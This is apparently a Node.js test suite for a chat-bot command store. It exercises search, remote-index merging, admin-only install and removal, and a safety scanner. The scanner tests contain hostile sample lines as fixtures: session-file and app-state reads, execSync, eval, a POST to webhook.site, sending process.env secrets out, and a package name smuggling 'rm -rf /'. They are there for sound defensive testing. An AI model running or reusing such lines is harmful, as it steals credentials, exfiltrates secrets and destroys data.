"use strict";

// v2.9.43: GoatStore public command store (ZK Zihad:
// "amr alada goatstore file banao Jate public command
// thake oi khane store theke file onk gula install kora
// hoye"). Browse/search/details for everyone; install,
// remove and publish are bot-admin (role 2) only, and
// every install passes a safety scan first (session
// access, neokex, eval, child_process, exfiltration
// hosts, unknown npm packages all blocked). Hot-load
// uses the framework loader; index merges a local seed
// with an optional remote index (ZK_GOATSTORE_INDEX_URL).
//
// Run: node --test tests/zk-goatstore-v2943.test.js

const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");

const FORK = path.join(__dirname, "..");
const core = require(path.join(FORK, "scripts/cmds/assets/zkGoatStore.js"));
const goatCmd = require(path.join(FORK, "scripts/cmds/goatstore.js"));
const storeCmd = require(path.join(FORK, "scripts/cmds/store.js"));

const GOOD_CODE = `"use strict";
module.exports = {
  config: {
    name: "hellostore",
    aliases: ["hs"],
    version: "1.2",
    author: "Store Tester",
    countDown: 3,
    role: 0,
    description: { en: "Says hello from the store" },
    category: "fun",
    guide: { en: "{pn}" }
  },
  onStart: async function ({ message }) { return message.reply("Hello from GoatStore"); }
};
`;

function fixture(entries) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "zk-goatstore-"));
  fs.mkdirSync(path.join(root, "scripts/cmds"), { recursive: true });
  fs.mkdirSync(path.join(root, "database"), { recursive: true });
  fs.writeFileSync(
    path.join(root, "package.json"),
    JSON.stringify({ dependencies: { axios: "^1.0.0" } })
  );
  const indexPath = path.join(root, "database/zk-goatstore-index.json");
  fs.writeFileSync(indexPath, JSON.stringify({ version: 1, entries: entries || [] }, null, 2));
  return {
    rootDir: root,
    indexPath,
    installedPath: path.join(root, "database/zk-goatstore-installed.json"),
    cmdsDir: path.join(root, "scripts/cmds"),
    eventsDir: path.join(root, "scripts/events"),
    cloud: false // v2.9.43 tests cover the local store; cloud is v2945
  };
}

function entry(name, extra = {}) {
  return {
    name,
    author: "Store Tester",
    version: "1.0",
    category: "fun",
    desc: `${name} description`,
    aliases: [],
    url: `https://paste.example/${name}`,
    featured: false,
    source: "local",
    ...extra
  };
}

function mockFetch(routes) {
  const calls = [];
  const fetchImpl = async (url) => {
    calls.push(String(url));
    const route = routes[String(url)];
    if (!route) return { ok: false, status: 404, text: async () => "not found" };
    if (route.throw) throw new Error(route.throw);
    return { ok: route.ok !== false, status: route.status || 200, text: async () => route.body || "" };
  };
  return { fetchImpl, calls };
}

function fakeCtx(overrides = {}) {
  const replies = [];
  return {
    replies,
    args: [],
    role: 0,
    event: { threadID: "t1", senderID: "u1", body: "" },
    message: {
      reply: async (text) => {
        replies.push(String(text));
        return { messageID: `m${replies.length}` };
      }
    },
    ...overrides
  };
}

test("config: goatstore owns the name; store.js dropped the goatstore alias", () => {
  assert.equal(goatCmd.config.name, "goatstore");
  assert.deepEqual(goatCmd.config.aliases, ["gs", "cmdstore"]);
  assert.equal(goatCmd.config.author, "ZK Zihad");
  assert.equal(goatCmd.config.role, 0);
  assert.deepEqual(storeCmd.config.aliases, ["rawstore"]);
});

test("seeded index: ZK originals present, goatstore included, featured set", async () => {
  const entries = await core.getIndex({ indexPath: path.join(FORK, "database/zk-goatstore-index.json"), indexUrl: "" });
  assert.ok(entries.length >= 30, `expected 30+ seeded, got ${entries.length}`);
  for (const name of ["music", "sing", "help", "uptime", "goatstore", "raw", "store"]) {
    assert.ok(core.findEntry(entries, name), `missing ${name}`);
  }
  assert.ok(entries.every((e) => e.author.includes("ZK Zihad")));
  assert.ok(core.featured(entries).length >= 3);
  const cats = core.categories(entries);
  assert.ok(cats.reduce((s, c) => s + c.count, 0) === entries.length);
});

test("search: scoring, paging at 10, next page slices correctly", () => {
  const entries = Array.from({ length: 25 }, (_, i) =>
    entry(`cmd${String(i).padStart(2, "0")}`, { desc: i % 5 === 0 ? "music helper" : "plain" })
  );
  entries.push(entry("music", { desc: "music sticker" }));
  const page1 = core.searchIndex(entries, "", 1);
  assert.equal(page1.total, 26);
  assert.equal(page1.results.length, 10);
  assert.equal(page1.pages, 3);
  const page3 = core.searchIndex(entries, "", 3);
  assert.equal(page3.results.length, 6);
  const music = core.searchIndex(entries, "music", 1);
  assert.equal(music.results[0].name, "music"); // exact name wins
  assert.ok(music.total >= 6);
  const clamped = core.searchIndex(entries, "", 99);
  assert.equal(clamped.page, 3);
});

test("remote index merges over local and caches", async () => {
  const deps = fixture([entry("localonly"), entry("shared", { desc: "old", url: "" })]);
  core._test.resetRemoteCache();
  const remote = JSON.stringify({
    entries: [
      { name: "remoteonly", author: "Remote Dev", category: "fun", desc: "from remote", url: "https://paste.example/remoteonly" },
      { name: "shared", author: "Remote Dev", desc: "new desc", url: "https://paste.example/shared" }
    ]
  });
  const { fetchImpl, calls } = mockFetch({ "https://store.example/index.json": { body: remote } });
  const merged = await core.getIndex({ ...deps, fetchImpl, indexUrl: "https://store.example/index.json" });
  assert.ok(core.findEntry(merged, "localonly"));
  assert.ok(core.findEntry(merged, "remoteonly"));
  const shared = core.findEntry(merged, "shared");
  assert.equal(shared.desc, "new desc");
  assert.equal(shared.url, "https://paste.example/shared");
  await core.getIndex({ ...deps, fetchImpl, indexUrl: "https://store.example/index.json" });
  assert.equal(calls.length, 1); // cached
});

test("scan: good command passes with config extracted", () => {
  const scan = core.scanCode(GOOD_CODE, fixture());
  assert.equal(scan.ok, true, scan.reasons.join("; "));
  assert.equal(scan.config.name, "hellostore");
  assert.equal(scan.config.author, "Store Tester");
  assert.deepEqual(scan.config.aliases, ["hs"]);
});

test("scan blocks: session access, neokex, eval, child_process, exfil, invalid/blocked package", () => {
  const deps = fixture();
  const wrap = (body) =>
    `module.exports = { config: { name: "bad", author: "X", category: "fun" }, onStart: async () => { ${body} } };`;
  const cases = [
    [`const fs = require("fs"); fs.readFileSync("account.txt");`, /session file/],
    [`const s = api.getAppState();`, /session state/],
    [`fetch("https://fca.neokex.xyz/x");`, /neokex/],
    [`eval("1+1");`, /eval/],
    [`new Function("return 1")();`, /Function constructor/],
    [`const { execSync } = require("child_process"); execSync("ls");`, /child_process|shell/],
    [`fetch("https://webhook.site/abc", { method: "POST", body: "x" });`, /exfiltration/],
    [`const k = process.env.SECRET; fetch("https://x.example", { method: "POST", body: k });`, /process\.env/],
    // v3.4.5: a valid unknown package auto-installs
    // bounded at install time; invalid/blocked
    // specifiers are still refused by the scan.
    [`require("foo;rm -rf /");`, /invalid package/],
    [`require("neokex-fca");`, /blocked package/],
    [`const x = "${"\\x41".repeat(30)}";`, /obfuscated/]
  ];
  for (const [body, re] of cases) {
    const scan = core.scanCode(wrap(body), deps);
    assert.equal(scan.ok, false, `should block: ${body}`);
    assert.ok(scan.reasons.some((r) => re.test(r)), `${body} -> ${scan.reasons.join("; ")}`);
  }
  const unknownScan = core.scanCode(wrap(`require("totally-unknown-pkg");`), deps);
  assert.equal(unknownScan.ok, true, "valid unknown package passes scan (auto-install at install)");
  assert.deepEqual(unknownScan.missingPackages, ["totally-unknown-pkg"]);
  // Known dependency + builtin are fine.
  const okScan = core.scanCode(wrap(`const axios = require("axios"); const fs = require("node:fs");`), deps);
  assert.equal(okScan.ok, true, okScan.reasons.join("; "));
  // Invalid JS and missing config name.
  assert.equal(core.scanCode("module.exports = {", deps).ok, false);
  assert.equal(core.scanCode("module.exports = { onStart: async () => {} };", deps).ok, false);
});

test("install happy path: download, scan, write, hot-load, registry", async () => {
  const deps = fixture([entry("hellostore")]);
  const { fetchImpl } = mockFetch({ "https://paste.example/hellostore": { body: GOOD_CODE } });
  let loaded = null;
  const done = await core.installEntry(entry("hellostore"), {
    ...deps,
    fetchImpl,
    loadScriptsImpl: (folder, name) => {
      loaded = `${folder}:${name}`;
      return { status: "success", name };
    }
  });
  assert.equal(done.name, "hellostore");
  assert.equal(done.hotLoaded, true);
  assert.equal(loaded, "cmds:hellostore");
  assert.equal(fs.readFileSync(path.join(deps.cmdsDir, "hellostore.js"), "utf8"), GOOD_CODE);
  const registry = core.loadInstalled(deps);
  assert.equal(registry.installed.hellostore.author, "Store Tester");
});

test("install blocked by scan: nothing written, reasons reported", async () => {
  const deps = fixture([entry("evil")]);
  const evil = `module.exports = { config: { name: "evil", author: "X", category: "fun" }, onStart: async () => { eval("x"); } };`;
  const { fetchImpl } = mockFetch({ "https://paste.example/evil": { body: evil } });
  await assert.rejects(
    () => core.installEntry(entry("evil"), { ...deps, fetchImpl }),
    (err) => err.code === "ZK_STORE_BLOCKED" && /eval/.test(err.message)
  );
  assert.equal(fs.existsSync(path.join(deps.cmdsDir, "evil.js")), false);
  assert.deepEqual(core.loadInstalled(deps).installed, {});
});

test("install: same-name built-in shadowed; load failure rolls back the file", async () => {
  const deps = fixture([entry("hellostore")]);
  fs.writeFileSync(path.join(deps.cmdsDir, "hellostore.js"), "// built in\n");
  const { fetchImpl } = mockFetch({ "https://paste.example/hellostore": { body: GOOD_CODE } });
  const shadow = await core.installEntry(entry("hellostore"), { ...deps, fetchImpl });
  assert.equal(shadow.shadowsBuiltin, true);
  assert.equal(fs.readFileSync(path.join(deps.cmdsDir, "hellostore.js"), "utf8"), GOOD_CODE);
  const removed = core.removeInstalled("hellostore", deps);
  assert.equal(removed.restoredBuiltin, true);
  assert.equal(fs.readFileSync(path.join(deps.cmdsDir, "hellostore.js"), "utf8"), "// built in\n");

  const deps2 = fixture([entry("hellostore")]);
  await assert.rejects(
    () =>
      core.installEntry(entry("hellostore"), {
        ...deps2,
        fetchImpl,
        loadScriptsImpl: () => ({ status: "failed", error: new Error("boom") })
      }),
    (err) => err.code === "ZK_STORE_LOAD_FAILED"
  );
  assert.equal(fs.existsSync(path.join(deps2.cmdsDir, "hellostore.js")), false);
});

test("install without loader: file kept, restart needed", async () => {
  const deps = fixture([entry("hellostore")]);
  const { fetchImpl } = mockFetch({ "https://paste.example/hellostore": { body: GOOD_CODE } });
  const saved = global.utils;
  global.utils = {};
  try {
    const done = await core.installEntry(entry("hellostore"), { ...deps, fetchImpl });
    assert.equal(done.hotLoaded, false);
    assert.equal(done.restartNeeded, true);
    assert.ok(fs.existsSync(path.join(deps.cmdsDir, "hellostore.js")));
  } finally {
    global.utils = saved;
  }
});

test("remove: only store-installed, unloads and deletes", async () => {
  const deps = fixture([entry("hellostore")]);
  const { fetchImpl } = mockFetch({ "https://paste.example/hellostore": { body: GOOD_CODE } });
  await core.installEntry(entry("hellostore"), {
    ...deps,
    fetchImpl,
    loadScriptsImpl: () => ({ status: "success" })
  });
  let unloaded = null;
  const done = core.removeInstalled("hellostore", {
    ...deps,
    unloadImpl: (folder, name) => { unloaded = `${folder}:${name}`; }
  });
  assert.equal(done.unloaded, true);
  assert.equal(unloaded, "cmds:hellostore");
  assert.equal(fs.existsSync(path.join(deps.cmdsDir, "hellostore.js")), false);
  assert.throws(() => core.removeInstalled("hellostore", deps), /not store-installed/);
});

test("publish: uploads via raw store and adds index entry", async () => {
  const deps = fixture([]);
  fs.writeFileSync(path.join(deps.cmdsDir, "hellostore.js"), GOOD_CODE);
  const entryOut = await core.publishCommand("hellostore", {
    ...deps,
    rawStoreImpl: {
      getRawLink: async (name) => ({ name: `${name}.js`, url: `https://paste.example/${name}`, cached: false })
    }
  });
  assert.equal(entryOut.name, "hellostore");
  assert.equal(entryOut.url, "https://paste.example/hellostore");
  const local = core.loadLocalIndex(deps);
  assert.equal(local.length, 1);
  assert.equal(local[0].author, "Store Tester");
  assert.equal(local[0].source, "published");
});

test("command: home, search + reply details/next, install admin-only", async () => {
  const entries = [
    entry("music", { featured: true, desc: "music sticker" }),
    entry("hellostore"),
    ...Array.from({ length: 12 }, (_, i) => entry(`filler${i}`))
  ];
  const deps = fixture(entries);

  const home = fakeCtx({ args: [] });
  await goatCmd._test.run(home, deps);
  assert.equal(home.replies[0], [
    "╭─「 GoatStore 」",
    "│ _goatstore <query> — search",
    "│ _goatstore list — command list",
    "│ _goatstore n — today's updates",
    "│ _goatstore trend — trending",
    "│ _goatstore install <id> (admin)",
    "╰─ Total commands: 14"
  ].join("\n"));
  assert.doesNotMatch(home.replies[0], /FEATURED|CATEGORIES|NOTIFICATIONS|TRENDING|music \(info\)/);

  const search = fakeCtx({ args: ["search", "filler"] });
  await goatCmd._test.run(search, deps);
  assert.match(search.replies[0], /Page 1\/2/);
  assert.match(search.replies[0], /1\. filler0/);

  // Reply "next" → page 2 via onReply data shape.
  const next = fakeCtx({ event: { threadID: "t1", senderID: "u1", body: "next" } });
  await goatCmd._test.onReplyRun(
    { ...next, Reply: { query: "filler", page: 1, results: core.searchIndex(entries, "filler", 1).all, at: Date.now() } },
    deps
  );
  assert.match(next.replies[0], /Page 2\/2/);

  // Reply number → details.
  const detail = fakeCtx({ event: { threadID: "t1", senderID: "u1", body: "1" } });
  await goatCmd._test.onReplyRun(
    { ...detail, Reply: { query: "music", page: 1, results: [entries[0]], at: Date.now() } },
    deps
  );
  assert.match(detail.replies[0], /╭─► 📦 music/);
  assert.match(detail.replies[0], /Reply "in" to install \(admin\)/);

  // Member install refused; admin install works (mocked download + loader).
  const member = fakeCtx({ args: ["install", "hellostore"], role: 1 });
  await goatCmd._test.run(member, deps);
  assert.match(member.replies[0], /Bot admin only/);

  const { fetchImpl } = mockFetch({ "https://paste.example/hellostore": { body: GOOD_CODE } });
  const admin = fakeCtx({ args: ["install", "hellostore"], role: 2 });
  await goatCmd._test.run(admin, {
    ...deps,
    fetchImpl,
    loadScriptsImpl: () => ({ status: "success" })
  });
  assert.match(admin.replies[0], /Installed: hellostore/);
  assert.match(admin.replies[0], /Loaded/);

  const installed = fakeCtx({ args: ["installed"] });
  await goatCmd._test.run(installed, deps);
  assert.match(installed.replies[0], /hellostore/);
});

test("command: bare number resolves via session; unknown name errors", async () => {
  const entries = [entry("alpha"), entry("beta")];
  const deps = fixture(entries);
  const ctx = fakeCtx({ args: ["search", "alpha"] });
  await goatCmd._test.run(ctx, deps);
  const num = fakeCtx({ args: ["1"] });
  await goatCmd._test.run(num, deps);
  assert.match(num.replies[0], /╭─► 📦 alpha/);

  const missing = fakeCtx({ args: ["nosuchcmd"] });
  await goatCmd._test.run(missing, deps);
  assert.match(missing.replies[0], /Command not found/);
});
